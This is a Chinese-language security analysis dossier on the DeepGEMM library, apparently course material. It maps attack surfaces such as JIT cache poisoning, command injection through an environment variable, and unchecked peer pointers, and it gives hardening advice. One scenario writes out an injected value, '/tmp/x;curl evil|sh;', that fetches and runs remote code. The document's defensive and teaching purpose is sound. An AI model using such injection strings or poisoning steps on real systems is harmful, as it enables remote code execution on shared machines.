# DeepGEMM 安全分析档案

## 0. 一句话定位
面向 NVIDIA SM90/SM100 的 FP8/FP4/BF16 GEMM 与融合 MoE 算子库：安装期只编译一层薄 pybind11 外壳，全部设备代码在**运行时**由 DeepJIT 调 nvcc 生成、落盘缓存并用 `cuLibraryLoadData` 加载执行。

## 1. 基本信息

| 项 | 内容 |
|---|---|
| 许可证 | MIT（`LICENSE:1`，Copyright 2025 DeepSeek） |
| 语言/体量 | CUDA C++20 + Python + pybind11；187 文件 / 约 2.1 MB |
| commit | 源码快照未带 `.git`（仅 `.git` 目录元数据不可读），无法给出 commit |
| 上游 | https://github.com/deepseek-ai/DeepGEMM ；依赖子模块 CUTLASS、DeepJIT（`.gitmodules:1-6`） |
| 构建期执行代码 | **是**：`setup.py` 走 `CUDAExtension` 调 nvcc 编译 `csrc/python_api.cpp`；`install.sh:9-10` 执行 `python setup.py bdist_wheel && pip install dist/*.whl`；另有可选的预编译 wheel 下载分支 |

> 子模块说明：`third-party/deep_jit`、`third-party/cutlass` 在本快照未落地；DeepJIT 内容按 `sources/repos/DeepJIT/` 独立快照审阅，文中 `DeepJIT/…` 即该子模块路径。

## 2. 架构与关键文件

```
deep_gemm/             Python 包：算子 API、mega_moe 对称缓冲、utils（dist/mlopart）
  jit_hooks/           空包（预留 JIT 钩子）
  include/deep_gemm/   设备端头文件：impls/ layout/ mma/ ptx/ scheduler/ epilogue/
csrc/                 pybind11 入口 python_api.cpp
  apis/               参数校验 + 算子分发（gemm/attention/einsum/mega_moe…）
  jit_kernels/        heuristics 选块 + 生成源码
  runtime/            jit.hpp（DeepJIT 配置）、runtime.hpp（SMs/cuBLASLt）
  utils/              exception.hpp（DG_HOST_ASSERT）、compatibility.hpp
third-party/          cutlass、deep_jit（子模块，快照中为空）
tests/                test_* 含 compute-sanitizer 硬件级检查
```

数据流/信任边界：Python 调用 → `_C` 校验 shape/stride → heuristics 生成 kernel 源码 → DeepJIT 查/写磁盘缓存 → `sh -c "cd <cache> && nvcc ..."` 编译 → `kernel.cubin` → `cuLibraryLoadData` → `cuLaunchKernelEx`。信任边界依次是：① 构建机（setup.py/CMake）；② JIT 缓存目录与 `DG_JIT_*` 环境变量；③ nvcc 调用所用的 shell；④ NCCL/symm-mem 进程组内的对端 rank；⑤ 同机多租户（缓存目录、MLOPart/MPS）。

关键文件：`setup.py`、`install.sh`、`csrc/runtime/jit.hpp`、`csrc/apis/gemm.hpp`、`csrc/runtime/runtime.hpp`、`deep_gemm/__init__.py`、`deep_gemm/mega_moe/symmetric_buffer.py`、`deep_gemm/utils/dist.py`、`deep_gemm/utils/mlopart.py`。

## 3. 安全相关设计

**构建**：`setup.py:103-108` 用 `CUDAExtension` 编译；`setup.py:148-155` 把构建机上的 `DG_JIT_CACHE_DIR`/`DG_JIT_PRINT_COMPILER_COMMAND`/`DG_JIT_CPP_STANDARD` 写死进 wheel 的 `envs.py`，`deep_gemm/__init__.py:6-13` 在**每次 import** 时把它们回填到 `os.environ`——构建环境因此成为运行时行为的持久来源。`setup.py:176-200` 的预编译 wheel 下载走 `urllib.request.urlopen` 且无哈希/签名校验，但 `DG_USE_LOCAL_VERSION` 默认 1（`setup.py:24,178-179`），默认直接本地构建，下载分支实际未启用（README:179 的描述与代码不一致）。`CMakeLists.txt:1` 明示 CMake 仅供 IDE 索引，"real compilation is done via JIT"。

**JIT 与缓存**：`csrc/runtime/jit.hpp:14-31` 以 Python 包目录为 `library_root`、`"DG"` 为 env 前缀、`cutlass-<版本>` 为 extra signature 建 `deep_jit::Runtime`。缓存实现在 DeepJIT 子模块（`DeepJIT/include/deep_jit/cache/disk.hpp`）：默认根 `$HOME/.dj`（`disk.hpp:121-125`），条目路径 `<root>/cache/DG.<digest>`（`disk.hpp:140-143`），命中判据**仅**为 `.committed` 文件存在（`disk.hpp:145-152`），从不校验 cubin 内容；digest 由 FNV1a 派生（`DeepJIT/include/deep_jit/utils/hash.hpp:10-37`），是**缓存键而非完整性哈希**。加载即 `driver::lazy_cuLibraryLoadData(...)`（`DeepJIT/include/deep_jit/backend/cuda/kernel.hpp:72-73`），CUDA 二进制无签名验证。编译命令以 `sh -c` 执行，且路径靠 `str::join`（空白分隔、无引号）拼接：`DeepJIT/include/deep_jit/utils/command.hpp:36-39`、`DeepJIT/include/deep_jit/backend/cuda/backend.hpp:98-117`。

**通信**：库本身不实现 RDMA；`deep_gemm/utils/dist.py:12-31` 用 `MASTER_ADDR`/`MASTER_PORT` 组 `tcp://` NCCL 组；Mega MoE 用 `torch.distributed._symmetric_memory` 做 `symm_mem.empty` + `rendezvous`（`deep_gemm/mega_moe/symmetric_buffer.py:36-45`），组内对端指针 `handle.buffer_ptrs` 直接传入内核（`mega_moe/inference.py:159-171`），C++ 侧只用 `sym_buffer_ptrs.size()` 推 `num_ranks`、校验 buffer 字节数（`csrc/apis/mega_moe_inference.hpp:384-392`），**不校验指针落在缓冲区内**。

**内存**：host 侧校验较密（`csrc/apis/gemm.hpp:91-107,203-223,287-302`：major 类型、dtype、shape 一致、contiguous、TMA 16B 对齐 `csrc/jit_kernels/impls/runtime_utils.hpp:128-129`），失败抛 `DGException`（`csrc/utils/exception.hpp:30-37`）；设备侧用 `DG_DEVICE_ASSERT` 打印后 `asm("trap;")`（`deep_gemm/include/deep_gemm/common/exception.cuh:15-22`），属 fail-stop 而非越界防护。

**依赖**：`.gitmodules:1-6` 引入 CUTLASS（只拷 `include/{cute,cutlass}` 进 wheel，`setup.py:42-45,157-173`）与 DeepJIT；`third-party/tilelang_ops` 为源码内置。子模块未固定可见 commit，需按 tag 复核。

## 4. 攻击面清单

| # | 入口 | 前置条件 | 能力 | 影响 | 证据 |
|---|---|---|---|---|---|
| A1 | JIT 磁盘缓存命中 | 可写目标用户 `~/.dj/cache/`（同机低权用户、共享 NFS、错误权限） | 放入 `DG.<digest>/kernel.cubin` + 空 `.committed` | 用户态任意代码执行（恶意 cubin 由驱动加载） | `DeepJIT/include/deep_jit/cache/disk.hpp:143-152`、`DeepJIT/include/deep_jit/backend/cuda/kernel.hpp:63-73` |
| A2 | `DG_JIT_CACHE_DIR` 注入 shell 元字符 | 可影响进程环境（作业提交参数、`envs.py`、CI 变量） | 值拼进 `cd <path> && nvcc …` 的 `sh -c` | 命令注入，执行任意 shell 命令 | `DeepJIT/include/deep_jit/backend/cuda/backend.hpp:111-117`、`DeepJIT/include/deep_jit/utils/command.hpp:36-39`、`DeepJIT/include/deep_jit/utils/str.hpp:10-26` |
| A3 | 构建期环境变量持久化 | 能改构建环境或分发 wheel | 经 `envs.py` 把 `DG_JIT_*` 固化进包，import 时写入 `os.environ` | 供应链式持久化（指向攻击者缓存/编译器） | `setup.py:148-155`、`deep_gemm/__init__.py:6-13` |
| A4 | `_C.init(library_root_path)` 任意路径 | 调用方可控该路径（配置/插件） | 把任意目录设为 JIT include 根，`deep_gemm/**` 头文件被编译 | 编译期任意代码执行 | `csrc/apis/config.hpp:9-11`、`csrc/runtime/jit.hpp:14-22` |
| A5 | 恶意/异常 shape、`ks_cpu`、`grouped_layout` | 能调用 Python API | 超大 M/N/K 触发巨量 JIT 编译与显存分配 | 单进程 OOM/编译风暴、拖垮共卡邻居（DoS） | `csrc/apis/gemm.hpp:56-77,323-352`、`deep_gemm/include/deep_gemm/scheduler/gemm.cuh` |
| A6 | 进程组内恶意 rank | 能加入 NCCL/symm-mem 组（`MASTER_ADDR/PORT` 可达） | 提供伪造 `buffer_ptrs`、错误 `rank_idx` | 内核向任意设备地址写（跨 rank 数据破坏/越界写） | `deep_gemm/mega_moe/symmetric_buffer.py:41-44`、`mega_moe/inference.py:159-171`、`csrc/apis/mega_moe_inference.hpp:384-392` |
| A7 | MLOPart/MPS 子进程与 socketpair | 本机用户 | 传 fd/句柄、启停 MPS control daemon、改 `CUDA_MPS_PIPE_DIRECTORY` | 设备共享与句柄泄露面、MPS 隔离被绕过的运维风险 | `deep_gemm/utils/mlopart.py:31-34,104-112,117-132` |
| A8 | 预编译 wheel 下载 | 显式关闭本地版本（`DG_USE_LOCAL_VERSION=0`）且能劫持 DNS/HTTPS | 替换远端 wheel | 安装即任意代码执行（当前默认关闭） | `setup.py:176-200,48` |

## 5. 典型攻击场景

**场景一：共享训练集群的 JIT 缓存投毒（M11）**。低权租户在共享 NFS 预置 `~/.dj/cache/DG.<digest>/{kernel.cubin,.committed}`（`disk.hpp:166-175` 的 `shared` 判定只额外加组权限）→ 受害进程首次调用即命中 → `cuLibraryLoadData` 加载恶意 cubin → 在其 GPU 上下文执行任意 SASS。缓存键为不含完整性证明的 FNV1a，且不校验 cubin 与 `meta.json` 的对应关系，可枚举常用 shape 提高命中率。课程映射：M11 缓存完整性、M07 不可信构件。

**场景二：`DG_JIT_CACHE_DIR` 命令注入**。攻击链：攻击者能在作业脚本/CI 变量中设置 `DG_JIT_CACHE_DIR='/tmp/x;curl evil|sh;'` → 首次 miss 时构造 `cd /tmp/x;curl evil|sh; && /usr/local/cuda/bin/nvcc …` → `posix_spawn("/bin/sh","-c",command)`（`command.hpp:36-39`）执行注入命令。若服务端把用户可控字符串映射到该环境变量（"自定义缓存以加速冷启动"是常见特性），就从配置注入升级为主机 RCE。课程映射：M11 环境变量信任边界。

**场景三：推理服务的 shape 型 DoS（M07）**。攻击链：多租户推理网关按请求 shape 直接调用 `fp8_fp4_gemm_nt` → `k_grouped_*` 中 `ks_cpu` 逐元素累加 `sum_k`（`gemm.hpp:66-77`，`int` 累加无溢出检查）→ 随后按 `sum_k` 生成 TMA 描述符与分配 tensormap buffer（`gemm.hpp:417-421`）→ 超大 K 触发长时间 JIT 编译（分钟级）与显存耗尽，阻塞同卡其他租户；`num_sms` 与显存不由库内配额限制。

## 6. 弱点与设计权衡

**真实弱点**：(1) 缓存只认 `.committed`、无内容哈希/签名，且目录在用户家目录——共享 FS 上等于"可写即可执行"；(2) 编译命令以 `sh -c` 拼接未转义路径，隐含"环境变量可信"假设；(3) 构建期 env 被固化进 wheel 并在 import 回填 `os.environ`；(4) symm-mem 对端指针只校验数量/字节数，不校验区间。

**设计权衡（不应误报）**：运行时 JIT 是为 SM90/SM100 与 shape 特化的性能设计；`DG_DEVICE_ASSERT` 以 `asm("trap;")` 做 fail-stop 可接受；host 侧 `DG_HOST_ASSERT` 覆盖 dtype/shape/stride/对齐，正常路径不易被单 shape 打穿；`CUDAExtension` 编译自家 `python_api.cpp` 是标准 PyTorch 打包；`mlopart.py` 用 `-I`、`pass_fds`、临时目录 + `PDEATHSIG` 已较克制。

## 7. 加固建议

- **P0**：JIT 缓存条目增加完整性清单（cubin 的 SHA-256 写入 `meta.json` 并在加载前校验）；缓存目录强制 `0700` 且拒绝组/其他可写根；`DG_JIT_CACHE_DIR` 出现在多租户环境时默认禁用共享根。
- **P0**：用 `execv` 参数数组替代 `sh -c` 字符串拼接（DeepJIT 已有 `posix_spawn` 通道，改为不经 shell 即可）。
- **P1**：`envs.py` 不再持久化 `DG_JIT_CACHE_DIR` 等影响执行路径的变量，仅保留纯诊断开关；或加显式白名单与来源标注。
- **P1**：`_C.init()` 校验 `library_root` 位于包目录/白名单内，拒绝任意路径。
- **P1**：Mega MoE 侧校验 `sym_buffer_ptrs` 数量等于组成员数、每个指针落在 `[base, base+nbytes)` 内。
- **P2**：CI 中固定并审计子模块 commit（CUTLASS/DeepJIT），发布附带构建产物 SBOM；`compute-sanitizer` 门禁（`tests/test_sanitizer.py:55-80`）常态化。

## 8. 教学用法

- **M11（AI 基础设施安全）**：以"JIT 缓存投毒"为主线做 30 分钟推演：给定共享 NFS 家目录、`$HOME/.dj` 默认值、`.committed` 判定，让学员画出投毒→命中→`cuLibraryLoadData` 链，并对比 FNV1a 缓存键与内容哈希的差别。
- **M07（推理部署）**：用 `tests/test_mega_moe_inference.py` 讲部署期信任边界：symm mem 对端、`MASTER_ADDR/PORT`、`num_max_tokens_per_rank` 上限校验（`mega_moe_inference.hpp:43-54`），演示"参数上限=第一道 DoS 防线"。
- **实验**：在隔离虚拟机中只读复现 `setup.py:148-155` → 检查生成 wheel 内 `envs.py`，验证构建期环境写入运行时的路径。
- 预期结论：性能导向的运行时编译把"构建期代码执行"搬到了"运行期"，因此缓存目录权限、环境变量与编译器选择必须按与构建系统同等级别对待。

## 9. 证据摘录

1. `DeepJIT/include/deep_jit/cache/disk.hpp:143-152` —— 命中只看 `.committed`，不读 `meta.json`、不校验 cubin：
   ```cpp
   const auto path = paths[i] / "cache" / entry_name;
   const auto marker = path / kCommitFileName;
   if (not std::filesystem::exists(marker)) return false;
   try_update_mtime(marker);
   return true;
   ```
2. `DeepJIT/include/deep_jit/backend/cuda/kernel.hpp:63-73` —— 缓存内容直接交给驱动加载，无签名/哈希步骤：
   ```cpp
   auto data = run_in_iothread([cubin_path] { ... return read_bytes(cubin_path); });
   DJ_CUDA_DRIVER_CHECK(driver::lazy_cuLibraryLoadData(&library_handle, data.data(), ...));
   ```
3. `DeepJIT/include/deep_jit/backend/cuda/backend.hpp:111-117` —— 编译命令以字符串拼接后交给 shell：
   ```cpp
   const auto command = str::join(args);
   const auto cd_command = "cd " + dir.string() + " && ";
   const auto compiler_output = call_external_command(cd_command + command, print_compiler_command);
   ```
4. `deepseek-ai-security/sources/repos/DeepGEMM/setup.py:148-155` —— 构建期把 JIT 相关环境变量固化进 wheel 的 `envs.py`。
5. `deepseek-ai-security/sources/repos/DeepGEMM/deep_gemm/__init__.py:6-13` —— import 时把 `persistent_envs` 回填 `os.environ`，形成持久化配置注入点。
6. `deepseek-ai-security/sources/repos/DeepGEMM/csrc/apis/gemm.hpp:103-107` —— host 侧 shape/dtype 强校验，说明正常路径的下限防护：
   ```cpp
   const auto [m , k ] = check_ab_fp8_fp4(a.first, major_a, arch_major);
   const auto [n , k_] = check_ab_fp8_fp4(b.first, major_b, arch_major);
   const auto [m_, n_] = get_shape<2>(d);
   DG_HOST_ASSERT(m == m_ and n == n_ and k == k_);
   ```

## 10. 参考

- DeepGEMM README（JIT、`DG_JIT_*` 环境变量、构建选项）：https://github.com/deepseek-ai/DeepGEMM/blob/main/README.md
- DeepJIT 仓库（磁盘缓存、命令执行、哈希）：https://github.com/deepseek-ai/DeepJIT
- NVIDIA CUDA Driver API `cuLibraryLoadData`（加载 CUUBIN 无签名校验的设计）：https://docs.nvidia.com/cuda/cuda-driver-api/
- PyTorch `torch.distributed._symmetric_memory` 文档（rendezvous 与句柄交换）：https://pytorch.org/docs/stable/distributed.html
- 课程 M07《推理部署》、M11《AI 基础设施安全》讲义（本课程内部材料）
